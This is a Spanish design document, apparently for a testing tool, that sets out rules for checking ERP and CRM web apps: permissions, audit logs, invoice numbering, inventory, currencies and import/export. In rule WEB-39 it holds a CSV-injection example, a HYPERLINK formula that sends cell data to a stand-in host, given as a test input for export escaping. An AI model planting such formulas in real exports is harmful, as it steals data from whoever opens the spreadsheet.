# Perfil «web empresarial»: ERP, CRM y apps web de cualquier lenguaje

> Perfil de Puzel para apps web de empresa (inventario, facturas, contabilidad, clientes y ventas, reportes), hechas en
> Python, PHP, Ruby, Java, TypeScript o lo que sea. Investigado el 2026-12-20; estrellas según la API de GitHub ese día.
> Se suma a las [reglas universales](universales.md). Varias de las 273 reglas actuales ya cubren estos temas, pero
> **solo para apps hechas con el molde de Puzel** (rutas `/api/asientos`, `/api/saldos`…): aquí se explica cómo llevarlas a
> cualquier app vista desde afuera.

## 1. Para qué sirve en la vida real

- **Una pyme que quiere un ERP propio** (Odoo, ERPNext, Dolibarr…) adaptado a su negocio: necesita saber que, después de
  los cambios hechos con IA, las facturas siguen numeradas sin saltos, el inventario no queda en negativo y el vendedor
  no ve los sueldos.
- **Una contadora o un consultor** que instala un ERP abierto para varios clientes en el mismo servidor (multiempresa):
  los datos de una empresa no pueden aparecer en otra.
- **Un equipo de ventas** que adapta un CRM (Twenty, EspoCRM, SuiteCRM): permisos por equipo («solo veo mis clientes»),
  historial de cambios y exportar sin filtrar datos ajenos.
- **Alguien que elige una base en «Apps ya hechas»**: estas reglas dicen, con números, si la base sana sigue sana
  después de modificarla.

La diferencia con una web común es que aquí **los errores son legales y de dinero**: una factura borrada o un asiento
que
no cuadra no es un bug de pantalla, es un problema con el fisco.

## 2. Cómo lo hacen los repositorios grandes

| Repo | ★ | Licencia | Lenguaje | Prácticas concretas verificadas |
|---|---|---|---|---|
| [odoo/odoo](https://github.com/odoo/odoo) | 56,6k | LGPL-3.0 (GitHub dice NOASSERTION) | Python | Secuencias con modo **`no_gap`** («sin saltos», más lento) frente a `standard` ([ir_sequence.py](https://github.com/odoo/odoo/blob/master/odoo/addons/base/models/ir_sequence.py)); asientos con **hash de inalterabilidad** (`inalterable_hash`: «This document is protected by a hash») y `_check_balanced`; prohíbe borrar un asiento que «ya consumió un número de la secuencia y no es el último de la cadena» ([account_move.py](https://github.com/odoo/odoo/blob/master/addons/account/models/account_move.py)); multiempresa con `_check_company_auto` / `_check_company` en el ORM; API externa JSON-2 que valida **los mismos permisos, reglas de registro y accesos por campo** del usuario, con llaves que vencen ([docs](https://www.odoo.com/documentation/19.0/developer/reference/external_api.html)). |
| [frappe/erpnext](https://github.com/frappe/erpnext) + [frappe/frappe](https://github.com/frappe/frappe) | 42,3k + 11,3k | GPL-3.0 / MIT | Python | Documentos con estado **borrador → enviado → cancelado** (`docstatus`): un documento enviado no se borra (`check_permission_and_not_submitted` en [delete_doc.py](https://github.com/frappe/frappe/blob/develop/frappe/model/delete_doc.py)), se cancela y se «enmienda»; historial de cambios en el DocType `Version`; libro mayor que rechaza «Debit and Credit not equal» ([general_ledger.py](https://github.com/frappe/erpnext/blob/develop/erpnext/accounts/general_ledger.py)); `NegativeStockError` salvo que se active `allow_negative_stock` ([stock_ledger.py](https://github.com/frappe/erpnext/blob/develop/erpnext/stock/stock_ledger.py)). CI: pruebas en **MariaDB y PostgreSQL** (`server-tests-mariadb.yml`, `server-tests-postgres.yml`), `pip-audit` diario, reglas Semgrep propias. |
| [Dolibarr/dolibarr](https://github.com/Dolibarr/dolibarr) | 8k | GPL-3.0 | PHP | Módulo **BlockedLog** (registro inalterable firmado de eventos contables, exigido por la ley francesa antifraude); API REST con cabecera `DOLAPIKEY` y **`DOLAPIENTITY`** para elegir empresa en multiempresa ([api/index.php](https://github.com/Dolibarr/dolibarr/blob/develop/htdocs/api/index.php)); CI con `phpstan.yml`, `phan.yml`, pruebas en Windows (`ci-on-cron-windows.yml`). |
| [twentyhq/twenty](https://github.com/twentyhq/twenty) | 62,5k | AGPL-3.0 (GitHub dice NOASSERTION) | TypeScript | `ci-breaking-changes.yaml`: levanta la rama y `main`, siembra datos y **compara las respuestas GraphQL y OpenAPI** para detectar cambios incompatibles; `ci-cross-version-upgrade.yaml`: arranca la versión anterior en Docker, siembra datos, **actualiza y comprueba**; `ci-test-docker-compose.yaml`; endpoint `/healthz` en el compose. |
| [SuiteCRM/SuiteCRM](https://github.com/SuiteCRM/SuiteCRM) | 5,9k | AGPL-3.0 | PHP | «Security Groups» (permisos por grupo además de roles); pruebas con Codeception (`codeception.dist.yml`); `composer.lock` versionado. |
| [espocrm/espocrm](https://github.com/espocrm/espocrm) | 3,7k | AGPL-3.0 | PHP | Permisos por acción (`read`, `edit`, `delete`, `create`, `stream`) con niveles **all / team / own / no** ([Acl/Table.php](https://github.com/espocrm/espocrm/blob/master/application/Espo/Core/Acl/Table.php)); pruebas de integración en MySQL 8.4 y PostgreSQL con PHP 8.4 y 8.5. |
| [akaunting/akaunting](https://github.com/akaunting/akaunting) | 10,4k | BSL/propia (GitHub dice NOASSERTION) | PHP (Laravel) | `.env.testing` + `php artisan test --parallel` en CI (`tests.yml`); `SECURITY.md`. |
| [inventree/InvenTree](https://github.com/inventree/InvenTree) | 8,2k | MIT | Python (Django) | `migration_tests.yaml`: migraciones en SQLite, MySQL y PostgreSQL, y **bases reales de versiones viejas** (`inventree/test-db`: 1.0.0, 1.5.0, y una 0.10.0 que **debe fallar**); `import_export.yaml`: **exporta de PostgreSQL e importa en SQLite** y compara; `scorecard.yaml`. |
| [invoiceninja/invoiceninja](https://github.com/invoiceninja/invoiceninja) | 10,8k | Elastic-2.0 (GitHub dice NOASSERTION) | PHP (Laravel) | `phpunit.yml`; pruebas de navegador con Playwright (`playwright.config.ts`); especificación `openapi/`; `phpstan.neon`. |
| [metabase/metabase](https://github.com/metabase/metabase) | 51k | AGPL-3.0 + comercial | Clojure | Más de 100 workflows: `migrations.yml`, `cross-version.yml`, `cross-branch-migrations.yml`, `api-contracts.yml`, `e2e-tests.yml`, `lint.security.yml`, pruebas por conector de base de datos (`drivers.yml`); permisos de datos por grupo ([docs](https://www.metabase.com/docs/latest/permissions/introduction)). |

**Lo que se repite**: (1) los documentos con valor legal **no se editan ni se borran**, se cancelan o revierten; (2) los
permisos se aplican **en el servidor y también en la API**; (3) los grandes prueban **migraciones y actualizaciones con
datos reales viejos**, en más de un motor de base de datos; (4) importar/exportar se prueba de ida y vuelta.

### Normas

| Norma | Qué usa este perfil | Enlace |
|---|---|---|
| **OWASP ASVS 5.0** | V2 (validación y lógica de negocio: 2.3.1 pasos en orden, 2.3.3 transacciones completas o nada, 2.3.4 bloqueo para no vender dos veces lo mismo, 2.3.5 aprobación de dos personas para lo de alto valor, 2.4.1 anti-automatización); V8 (autorización: 8.2.1 por función, 8.2.2 por registro / IDOR, 8.2.3 por campo, 8.3.1 en el servidor, 8.3.2 cambios de permisos inmediatos, 8.4.1 aislamiento entre empresas); V16 (registro: 16.2.1 quién/qué/cuándo/dónde, 16.2.2 horas en UTC o con zona, 16.3.1 inicios de sesión, 16.3.2 accesos negados). | [ASVS 5.0](https://github.com/OWASP/ASVS/tree/master/5.0/en) |
| **OWASP Top 10 de API** | BOLA (acceso a objetos ajenos), BOPLA (campos), BFLA (funciones). | [owasp.org/API-Security](https://owasp.org/API-Security/) |
| **OWASP CSV Injection** | Celdas que empiezan con `=`, `+`, `-`, `@` en exportaciones. | [owasp.org/www-community/attacks/CSV_Injection](https://owasp.org/www-community/attacks/CSV_Injection) |
| **Directiva IVA UE 2006/112/CE, art. 226(2)** | La factura lleva «un número secuencial, basado en una o varias series, que la identifica de forma única». (Que sea «sin saltos» es la lectura habitual de los practicantes; el texto dice «secuencial».) | [art. 226](https://www.legislation.gov.uk/eudr/2006/112/article/226) |
| **ISO 4217** | Códigos de moneda y **cantidad de decimales** de cada una (CLP 0, USD 2, KWD 3). | [iso.org](https://www.iso.org/iso-4217-currency-codes.html) |
| **CLDR (Unicode)** | Formatos de fecha, número y moneda por idioma y país. | [cldr.unicode.org](https://cldr.unicode.org/) |

Cada país agrega lo suyo (p. ej. en Chile los folios de factura electrónica los autoriza el SII). Este perfil no
implementa reglas de un país: comprueba los invariantes comunes.

## 3. Cómo se prueba desde afuera una app que no es del molde

Las 273 reglas actuales llaman a rutas conocidas (`/api/asientos`). Una app ajena tiene las suyas. La propuesta:

1. **Ficha de arranque** (plan §8.1). Puzel deduce cómo encender la app, en este orden:
   - `docker-compose.yml`/`compose.yaml` (Twenty, frappe_docker `pwd.yml` con puerto 8080, InvenTree `contrib/container`) → `docker compose up -d` y espera a la sonda de salud (`/healthz` en Twenty).
   - Django: `manage.py` → `migrate`, `createsuperuser --noinput` (con `DJANGO_SUPERUSER_*`), `runserver`.
   - Frappe: `bench new-site --admin-password … --install-app erpnext`, `bench start`.
   - Odoo: `odoo-bin -d prueba -i base --without-demo=all` (o la imagen oficial `odoo` de Docker).
   - Laravel (Akaunting, Invoice Ninja): `.env.example`→`.env`, `php artisan key:generate`, `migrate --seed`, `serve`.
   - PHP sin framework (Dolibarr, EspoCRM, SuiteCRM): imagen Docker oficial o instalador por línea de comandos (EspoCRM `command.php`, Dolibarr `install/`); si solo hay asistente web, se recorre con Playwright una vez.
   - Rails: `bin/rails db:setup`, `bin/rails server`. Java: `mvn spring-boot:run` o el `.jar`.
   - Pruebas propias: `manage.py test`, `bench run-tests`, `odoo-bin --test-enable`, `php artisan test`, `phpunit`, `bundle exec rspec`, `mvn test`.
2. **Un «adaptador» por app**: un archivo corto que traduce las acciones de las reglas («entrar como vendedor»,
   «crear factura», «emitirla», «borrarla») a la API real de esa app: Odoo JSON-2 (`POST /json/2/<modelo>/<método>`,
   `Authorization: bearer`), Frappe REST (`/api/resource/<DocType>`, `/api/method/…`), Dolibarr (`/api/index.php/…`,
   `DOLAPIKEY`, `DOLAPIENTITY`), EspoCRM (`/api/v1/…`), Invoice Ninja (`/api/v1/…` y su `openapi/`), Twenty (GraphQL y
   REST), InvenTree (`/api/…`), Metabase (`/api/session`). Si no hay API para algo, el adaptador usa el navegador
   (Playwright). La IA barata **propone** el adaptador; las reglas lo usan **sin IA** y deterministas. Un adaptador que
   no sabe hacer una acción → la regla da «no se pudo», nunca «cumple».
3. **Servicios de mentira** (plan §8.2): correo con [Mailpit](https://github.com/axllent/mailpit) (MIT, 11k★) o el
   servidor de correo de Puzel; pagos con el simulador de Puzel o [stripe-mock](https://github.com/stripe/stripe-mock)
   (MIT); cualquier otro HTTP con [WireMock](https://github.com/wiremock/wiremock) (Apache-2.0, 7,5k★). Se apuntan con
   las variables de entorno de la app (SMTP_HOST, MAIL_HOST…).
4. **Herramientas de afuera**: [Playwright](https://github.com/microsoft/playwright) (Apache-2.0, 103k★) para el
   navegador; [Schemathesis](https://github.com/schemathesis/schemathesis) (MIT, 3,9k★) para atacar una API con su
   OpenAPI; [OWASP ZAP](https://github.com/zaproxy/zaproxy) (Apache-2.0, 16,5k★) en modo pasivo/baseline;
   [oasdiff](https://github.com/oasdiff/oasdiff) (Apache-2.0, 1,5k★) para comparar dos OpenAPI.

## 4. Las reglas

`Estado`: **Hoy** = se mide con lo que Puzel ya tiene (o leyendo archivos). **Infra** = necesita ficha de arranque,
adaptador, Docker encerrado u otra pieza nueva. Casi todas son Infra, porque requieren encender una app ajena: lo que
sí existe hoy es **la lógica** (en `comprobar/contabilidad.ts`, `tienda.ts`, `suscripciones.ts`, `owasp.ts`), que se
reutiliza a través del adaptador. Donde una regla ya existe para el molde, se indica su número.

### A. Arranque y actualización

**WEB-01 · Se puede encender sola desde cero.**
- Por qué: si encenderla requiere pasos a mano, nadie puede probarla ni recuperarla tras un desastre.
- Prueba sola: la ficha de arranque enciende la app con base de datos vacía y llega a la pantalla de entrada (HTTP 200 en la ruta de entrada) en menos de 5 minutos.
- Herramienta: Docker/Podman o el runtime del lenguaje; arnés de Puzel.
- Base: Twenty `ci-test-docker-compose.yaml`; frappe_docker `pwd.yml`.
- Estado: **Hoy** con la app encendida (`perfiles/empresa/`, imágenes oficiales de Dolibarr, InvenTree, Odoo, Twenty y ERPNext).

**WEB-02 · Hay una forma de crear el primer administrador sin pantalla.**
- Por qué: sin eso, cada prueba necesita a una persona haciendo clic en un asistente de instalación.
- Prueba sola: la ficha tiene un comando (`createsuperuser --noinput`, `bench new-site --admin-password`, `artisan`, variables de la imagen Docker) y con él se puede iniciar sesión por la API.
- Herramienta: arnés de Puzel.
- Base: Django, Frappe, imágenes Docker oficiales de Odoo y Dolibarr.
- Estado: **Hoy** con la app encendida (variables de la imagen, `odoo -i`, `bench new-site` o registro por la API).

**WEB-03 · Las migraciones funcionan en una base vacía y en cada motor que dice soportar.**
- Por qué: una migración que solo funciona en SQLite rompe la instalación de quien usa PostgreSQL.
- Prueba sola: correr migraciones en cada motor del README (contenedores desechables de PostgreSQL/MariaDB/MySQL); cumple si todas terminan y la app arranca.
- Herramienta: Docker; Testcontainers (MIT) opcional.
- Base: InvenTree (SQLite, MySQL, PostgreSQL), ERPNext (MariaDB y PostgreSQL), EspoCRM (MySQL y PostgreSQL).
- Estado: **Infra**.

**WEB-04 · Actualizar desde la versión anterior conserva los datos.**
- Por qué: el día que se actualiza un ERP con 5 años de facturas es el más peligroso.
- Prueba sola: se enciende la última versión publicada, se siembran datos con el adaptador (clientes, facturas, stock), se cambia al código nuevo, se migra y se comparan los datos (conteos, totales, saldos) antes y después.
- Herramienta: arnés + adaptador.
- Base: Twenty `ci-cross-version-upgrade.yaml`, InvenTree `test-db`, Metabase `cross-version.yml`.
- Estado: **Infra**.

**WEB-05 · Tiene una ruta de salud.**
- Por qué: sin ella no se sabe si está viva; los respaldos y reinicios automáticos dependen de eso.
- Prueba sola: busca rutas `/health`, `/healthz`, `/api/health`, `/api/method/ping` (Frappe) o `healthcheck` en el compose; responde 200 sin sesión y sin datos internos.
- Herramienta: arnés.
- Base: compose de Twenty (`curl --fail http://localhost:3000/healthz`).
- Estado: **Hoy**: en el compose y el código (estático) y con la app encendida (pide la ruta sin sesión).

### B. Permisos por rol, por registro, por campo y por empresa

**WEB-06 · Sin sesión no se ve nada privado.**
- Por qué: es el error más caro y más común.
- Prueba sola: se listan las rutas de la API (del OpenAPI, del adaptador o rastreando la app con sesión) y se piden sin sesión; falta si alguna devuelve datos de negocio (200 con registros).
- Herramienta: arnés; ZAP (Apache-2.0) para el rastreo.
- Base: ASVS 8.2.1; regla del molde en `owasp.ts`.
- Estado: **Hoy** con la app encendida (rutas que declara el adaptador, sin sesión y con llaves inventadas).

**WEB-07 · Cada rol solo hace lo que le toca.**
- Por qué: un vendedor que puede aprobar sus propios descuentos o ver sueldos es fraude esperando ocurrir.
- Prueba sola: con el adaptador se crean dos usuarios (p. ej. «vendedor» y «contador»); el vendedor intenta acciones del contador (emitir asiento, ver nómina, cambiar impuestos); falta si alguna funciona.
- Herramienta: arnés + adaptador.
- Base: ASVS 8.2.1 (BFLA); roles de Odoo, Frappe («Role Permission»), EspoCRM.
- Estado: **Hoy**: rutas sin control (estático) y con la app encendida (un usuario limitado intenta algo de administrador; antes, el administrador lo hace como control).

**WEB-08 · No se puede ver ni cambiar un registro ajeno cambiando el número en la dirección.**
- Por qué: «/factura/1041» → «/factura/1042» y se ven las facturas de otro cliente (IDOR).
- Prueba sola: el usuario A crea un registro; el usuario B (con permiso «solo lo mío») lo pide por id por la API y por el navegador, y lo intenta editar y borrar; falta si alguna funciona.
- Herramienta: arnés + adaptador.
- Base: ASVS 8.2.2; OWASP API1 (BOLA); nivel `own` de EspoCRM.
- Estado: **Hoy** con la app encendida donde la app tiene «solo lo mío» (Dolibarr); en InvenTree, Odoo, Twenty y ERPNext «no aplica» con el motivo. Solo por la API (falta el navegador).

**WEB-09 · Los campos protegidos no se ven ni se cambian sin permiso.**
- Por qué: aunque el vendedor vea al empleado, no debe ver su sueldo; ni cambiar el «costo» de un producto mandando un campo extra.
- Prueba sola: el adaptador declara campos sensibles (costo, sueldo, límite de crédito); un usuario sin permiso los pide (no deben venir) y los manda en una edición (no deben cambiar).
- Herramienta: arnés + adaptador.
- Base: ASVS 8.2.3 (BOPLA); niveles de permiso por campo («Perm Level») de Frappe; acceso por campo en la API de Odoo.
- Estado: **Infra**.

**WEB-10 · Los datos de una empresa no aparecen en otra.**
- Por qué: en multiempresa, que la empresa B vea las ventas de la A es un desastre comercial y legal.
- Prueba sola: dos empresas con un usuario cada una; se crea de todo en A; desde B se prueba listar, buscar, pedir por id, exportar, reportes y autocompletar; además se intenta crear en B un documento que apunte a un cliente de A. Falta si algo de A aparece o se acepta.
- Herramienta: arnés + adaptador.
- Base: ASVS 8.4.1; `_check_company` de Odoo; `DOLAPIENTITY` de Dolibarr; regla 164 del molde.
- Estado: **Hoy** con la app encendida en Odoo (empresas) y Twenty (espacios de trabajo); Dolibarr necesita Multicompany y en ERPNext los clientes son compartidos: sin medir.

**WEB-11 · Quitar un permiso vale de inmediato.**
- Por qué: a la persona despedida se le quita el acceso, pero su sesión abierta sigue sirviendo.
- Prueba sola: con sesión abierta del usuario, el admin le quita el rol (o lo desactiva); la siguiente petición del usuario debe fallar.
- Herramienta: arnés + adaptador.
- Base: ASVS 8.3.2.
- Estado: **Hoy** con la app encendida.

**WEB-12 · La API respeta exactamente los mismos permisos que las pantallas.**
- Por qué: es común que la pantalla oculte un botón pero la API acepte la acción.
- Prueba sola: las pruebas WEB-07 a WEB-10 se corren dos veces: por la API y por el navegador (Playwright); los resultados deben coincidir.
- Herramienta: Playwright + adaptador.
- Base: ASVS 8.3.1 (en el servidor, no en el navegador); la API JSON-2 de Odoo declara validar los mismos permisos.
- Estado: **Infra**.

**WEB-13 · Nadie se da más poder del que tiene.**
- Por qué: un gerente que puede hacerse administrador, o darle a otro más permisos que los suyos, rompe todo el esquema.
- Prueba sola: un usuario con permiso de gestionar usuarios intenta darse rol admin, crear un admin o editar a alguien de rango mayor.
- Herramienta: arnés + adaptador.
- Base: regla 166 del molde; ASVS 8.2.1.
- Estado: **Hoy** con la app encendida (Dolibarr, InvenTree, Odoo); en Twenty y ERPNext sin medir (no hay un rol que gestione usuarios sin ser administrador).

**WEB-14 · Los archivos adjuntos tienen los mismos permisos que su documento.**
- Por qué: la factura está protegida, pero su PDF queda en una URL pública adivinable.
- Prueba sola: se adjunta un archivo a un registro de A; se pide la URL del archivo sin sesión y como B.
- Herramienta: arnés + adaptador.
- Base: ASVS V5 (manejo de archivos) y 8.2.2.
- Estado: **Infra**.

### C. Auditoría (quién cambió qué)

**WEB-15 · Los cambios en documentos importantes quedan registrados con quién, cuándo, antes y después.**
- Por qué: sin historial, ante un descuadre nadie puede saber qué pasó.
- Prueba sola: se edita un cliente, un precio y una factura en borrador; el adaptador lee el historial (Frappe `Version`, Odoo `mail.tracking.value`, tablas de log) y verifica usuario, hora, valor viejo y nuevo.
- Herramienta: arnés + adaptador.
- Base: ASVS 16.2.1; DocType `Version` de Frappe; seguimiento de campos de Odoo.
- Estado: **Hoy** con la app encendida (solo el cambio de un cliente; falta precio y factura en borrador).

**WEB-16 · El historial no se puede editar ni borrar por usuarios normales.**
- Por qué: un historial que el culpable puede borrar no sirve.
- Prueba sola: un usuario no admin intenta editar o borrar entradas del historial por la API.
- Herramienta: arnés + adaptador.
- Base: BlockedLog de Dolibarr (firmado); hash de inalterabilidad de Odoo.
- Estado: **Infra**.

**WEB-17 · Se registran los inicios de sesión, buenos y fallidos, y los accesos negados.**
- Por qué: es la primera pista ante un robo de cuenta.
- Prueba sola: un ingreso bueno, uno con contraseña mala y un acceso negado; se buscan en el registro de la app (tabla o archivo declarado en la ficha) sin que aparezca la contraseña.
- Herramienta: arnés.
- Base: ASVS 16.3.1, 16.3.2, 16.2.5.
- Estado: **Infra**.

**WEB-18 · Las horas del registro llevan zona horaria.**
- Por qué: «14:00» sin zona no sirve para reconstruir lo que pasó en una empresa con sucursales.
- Prueba sola: las horas que devuelve la API/el log están en UTC o con desfase (`Z`, `+00:00`, `-03:00`).
- Herramienta: arnés.
- Base: ASVS 16.2.2.
- Estado: **Infra**.

### D. Contabilidad y facturas

**WEB-19 · Todo asiento cuadra: debe igual a haber.**
- Por qué: un asiento descuadrado deja los estados financieros falsos.
- Prueba sola: por el adaptador se intentan asientos que no cuadran, con negativos y de una línea (como la regla 174 del molde); todos deben rechazarse y los saldos no cambiar. Además, después de toda la batería, la suma total de debe = haber en el libro.
- Herramienta: arnés + adaptador (reutiliza `comprobar/contabilidad.ts`).
- Base: «Debit and Credit not equal» de ERPNext; `_check_balanced` de Odoo; regla 174.
- Estado: **Infra** (lógica: **Hoy**).

**WEB-20 · Un documento emitido no se edita ni se borra; se cancela o se revierte.**
- Por qué: es exigencia legal en casi todos los países y la base de cualquier auditoría.
- Prueba sola: se emite una factura (y un asiento); se intenta editarla, borrarla y cambiar su monto por la API; debe fallar. Debe existir la forma de cancelar/emitir nota de crédito y, tras hacerlo, el original sigue existiendo.
- Herramienta: arnés + adaptador.
- Base: `docstatus` y `check_permission_and_not_submitted` de Frappe; hash de Odoo; regla 175.
- Estado: **Hoy**: borrado sin mirar el estado (estático) y con la app encendida (la anterior y la última emitida; antes, cambiar y borrar un borrador como control).

**WEB-21 · Las facturas se numeran en orden, sin saltos y sin repetidos, aunque se emitan muchas a la vez.**
- Por qué: números repetidos o saltos son motivo de multa y de sospecha de facturas ocultas.
- Prueba sola: se emiten 30 facturas en paralelo (10 a la vez) más algunas que fallan a propósito a mitad del proceso; se leen los números de esa serie: deben ser consecutivos y únicos.
- Herramienta: arnés + adaptador.
- Base: Directiva IVA UE art. 226(2); `no_gap` de `ir_sequence` en Odoo (Odoo advierte que el modo `standard` sí puede dejar saltos).
- Estado: **Hoy**: cálculo del número (estático) y con la app encendida (30 emisiones, 10 a la vez, con 3 que fallan).

**WEB-22 · Borrar un borrador no deja un hueco en la numeración.**
- Por qué: si el número se asigna al crear el borrador, borrarlo deja un salto inexplicable.
- Prueba sola: se crean dos borradores, se borra uno, se emiten ambos/otro y se verifica la secuencia; o, si la app lo prohíbe, que el rechazo sea explícito (como Odoo: «ya consumió un número y no es el último»).
- Herramienta: arnés + adaptador.
- Base: `_unlink_forbid_parts_of_chain` de Odoo.
- Estado: **Infra**.

**WEB-23 · Un período cerrado no se toca.**
- Por qué: los impuestos de un mes ya declarado no pueden cambiar después.
- Prueba sola: como la regla 176: se cierra el mes pasado y se intenta registrar, editar o revertir con fecha de ese mes.
- Herramienta: arnés + adaptador.
- Base: regla 176; «fecha de bloqueo» de Odoo y «Accounting Period» de ERPNext.
- Estado: **Infra**.

**WEB-24 · El total del documento es la suma de sus líneas, con una sola regla de redondeo.**
- Por qué: 3 × 0,10 no siempre da 0,30 con números de coma flotante; diferencias de un peso descuadran el libro.
- Prueba sola: se crean facturas con cantidades y precios difíciles (0,1; 1/3; 19 % de impuesto sobre 9,99) y se compara el total con la suma de líneas, redondeando según los decimales de la moneda; además el asiento generado cuadra exacto.
- Herramienta: arnés + adaptador.
- Base: regla 178; ISO 4217 (decimales por moneda).
- Estado: **Infra**.

**WEB-25 · El dinero no se guarda como número de coma flotante.**
- Por qué: es la causa de los descuadres de centavos.
- Prueba sola (estática): en el esquema/migraciones, columnas de montos (`amount`, `total`, `price`, `debit`…) son `DECIMAL/NUMERIC` o enteros en centavos, no `FLOAT/DOUBLE/REAL`.
- Herramienta: propia (lee migraciones de Django, Laravel, Rails, Alembic, SQL).
- Base: práctica de Odoo (campos `Monetary`) y Frappe (`Currency` con precisión).
- Estado: **Hoy**.

**WEB-26 · Las notas de crédito apuntan a la factura que corrigen y no pasan su monto.**
- Por qué: una nota de crédito suelta o mayor que la factura permite devolver dinero que nunca se cobró.
- Prueba sola: se intenta una nota de crédito sin factura, una mayor que el saldo y dos que juntas superan el total.
- Herramienta: arnés + adaptador.
- Base: Directiva (UE) 2025/516 (las facturas correctivas llevarán el número de la original, desde 2030); notas de crédito de ERPNext («Return Against»).
- Estado: **Infra**.

**WEB-27 · Lo de alto valor necesita la aprobación de una segunda persona.**
- Por qué: una sola persona no debe poder pagar 5 millones a un proveedor.
- Prueba sola: como la regla 177: un pago o descuento sobre el umbral no se ejecuta hasta que otra persona con permiso lo apruebe; quien lo pidió no puede aprobarlo.
- Herramienta: arnés + adaptador + servicio de pagos de mentira.
- Base: ASVS 2.3.5; regla 177.
- Estado: **Infra** (solo si la app declara flujos de aprobación).

**WEB-28 · Una operación a medias se deshace entera.**
- Por qué: si al emitir la factura se cae el servidor, no puede quedar la factura sin su asiento o el stock descontado sin venta.
- Prueba sola: se hace fallar a propósito un paso (el servicio de correo o de PDF de mentira responde error, o se corta la base a mitad) y se verifica que no quedan registros a medias.
- Herramienta: arnés + servicios de mentira que fallan.
- Base: ASVS 2.3.3.
- Estado: **Infra**.

### E. Inventario

**WEB-29 · El stock no queda negativo (salvo que el negocio lo active a propósito).**
- Por qué: vender lo que no existe genera pedidos imposibles y costos falsos.
- Prueba sola: con 5 unidades se intenta despachar 6, y luego 5 despachos de 2 en paralelo; el stock final no baja de 0. Si la app tiene la opción de permitirlo, se prueba con la opción apagada (por defecto).
- Herramienta: arnés + adaptador.
- Base: `NegativeStockError` / `allow_negative_stock` de ERPNext; ASVS 2.3.4; regla 123.
- Estado: **Hoy** con la app encendida (con una salida normal de control; también marca «acepta y recorta sin avisar»).

**WEB-30 · Cada movimiento de stock queda en un historial que cuadra con el saldo.**
- Por qué: si el saldo no se puede explicar con movimientos, no se puede auditar el inventario.
- Prueba sola: después de entradas, salidas, transferencias y ajustes, la suma de movimientos por producto y bodega = saldo mostrado.
- Herramienta: arnés + adaptador.
- Base: «Stock Ledger» de ERPNext; historial de stock de InvenTree.
- Estado: **Infra**.

**WEB-31 · Transferir entre bodegas no crea ni destruye unidades.**
- Prueba sola: total de todas las bodegas antes = después de 20 transferencias, incluidas algunas que fallan.
- Por qué: es un error típico de transacciones a medias.
- Herramienta: arnés + adaptador.
- Base: ASVS 2.3.3.
- Estado: **Infra**.

**WEB-32 · Las conversiones de unidad son consistentes.**
- Por qué: comprar en cajas de 12 y vender por unidad es donde aparecen «unidades fantasma».
- Prueba sola: comprar 2 cajas (×12) y vender 24 unidades deja stock 0 exacto; vender 25 se rechaza (con WEB-29).
- Herramienta: arnés + adaptador.
- Base: «UOM Conversion» de ERPNext; unidades de Odoo.
- Estado: **Infra** (solo si la app maneja unidades).

### F. Impuestos y monedas

**WEB-33 · Cada moneda usa sus decimales.**
- Por qué: cobrar 1.000,50 pesos chilenos no existe; mostrar 3 decimales en dólares confunde.
- Prueba sola: se crean documentos en CLP, USD y una de 3 decimales (KWD o BHD) si la app las tiene; se verifica que montos y redondeo respetan ISO 4217.
- Herramienta: arnés + adaptador; tabla ISO 4217 (zod mantiene una en CI: `iso-4217.yml`).
- Base: ISO 4217.
- Estado: **Infra**.

**WEB-34 · El tipo de cambio queda guardado en el documento.**
- Por qué: si el tipo de cambio se recalcula cada vez, una factura de hace un año cambia de valor en pesos.
- Prueba sola: factura en USD con tipo X; se cambia el tipo del día; la factura vieja mantiene su valor en moneda base.
- Herramienta: arnés + adaptador.
- Base: `conversion_rate` de ERPNext; tasas por fecha de Odoo.
- Estado: **Infra**.

**WEB-35 · Cambiar una tasa de impuesto no cambia facturas ya emitidas.**
- Prueba sola: se emite con 19 %, se cambia la tasa a 20 %, se reabre/lee/reimprime la vieja: sigue con 19 %.
- Por qué: reescribir el pasado es falsear documentos.
- Herramienta: arnés + adaptador.
- Base: WEB-20 aplicado a impuestos.
- Estado: **Infra**.

**WEB-36 · El impuesto se calcula igual en pantalla, en el PDF y en la API.**
- Por qué: si el PDF dice una cosa y la contabilidad otra, la factura es inválida.
- Prueba sola: se compara el impuesto del documento por API con el texto del PDF generado (extraído con `pdftotext`) y con el asiento contable.
- Herramienta: arnés + poppler-utils (`pdftotext`, GPL-2.0, programa aparte).
- Base: práctica de Invoice Ninja (PDF en las pruebas).
- Estado: **Infra**.

### G. Importar y exportar

**WEB-37 · Importar una planilla con errores no deja datos a medias y dice qué fila falló.**
- Por qué: importar 5.000 clientes y que entren 3.217 sin saber cuáles es peor que no importar.
- Prueba sola: CSV con 100 filas, 3 malas (fecha inválida, correo repetido, número con texto); la app debe rechazar todo o importar 97 y nombrar las 3 filas. Nunca silencio.
- Herramienta: arnés + adaptador.
- Base: «Data Import» de Frappe (registro por fila); InvenTree `import_export.yaml`.
- Estado: **Infra**.

**WEB-38 · Exportar e importar de vuelta da lo mismo.**
- Por qué: es la garantía de poder irse a otro sistema o restaurar datos.
- Prueba sola: se siembran datos, se exporta, se importa en una instalación nueva y se comparan conteos y valores.
- Herramienta: arnés + adaptador.
- Base: InvenTree (exporta de PostgreSQL, importa en SQLite y compara).
- Estado: **Infra**.

**WEB-39 · Las exportaciones a planilla no ejecutan fórmulas.**
- Por qué: un cliente llamado `=HYPERLINK("http://malo/?"&A1)` roba datos cuando el contador abre el Excel.
- Prueba sola: se crea un registro con nombre `=1+1`, `@SUM(1)`, `+cmd`; se exporta a CSV/XLSX y se verifica que la celda queda como texto (escapada con `'`).
- Herramienta: arnés + adaptador; `openpyxl` (MIT) para leer XLSX.
- Base: [OWASP CSV Injection](https://owasp.org/www-community/attacks/CSV_Injection).
- Estado: **Infra**.

**WEB-40 · Exportar respeta los permisos.**
- Por qué: es la forma más fácil de sacar todos los datos que la pantalla no muestra.
- Prueba sola: el usuario «solo lo mío» exporta clientes; el archivo solo trae los suyos y sin campos protegidos (WEB-09).
- Herramienta: arnés + adaptador.
- Base: ASVS 8.2.2/8.2.3.
- Estado: **Infra**.

**WEB-41 · Las importaciones grandes no se caen.**
- Por qué: los timeouts a mitad de importación dejan datos a medias (ver WEB-37).
- Prueba sola: CSV de 20.000 filas: termina (en segundo plano si hace falta) y el conteo final es exacto.
- Herramienta: arnés + adaptador.
- Base: ASVS 2.3.3.
- Estado: **Infra**.

### H. Respaldos y restauración

**WEB-42 · Hay un comando documentado para respaldar.**
- Por qué: sin respaldo probado, un disco dañado es el fin de la empresa.
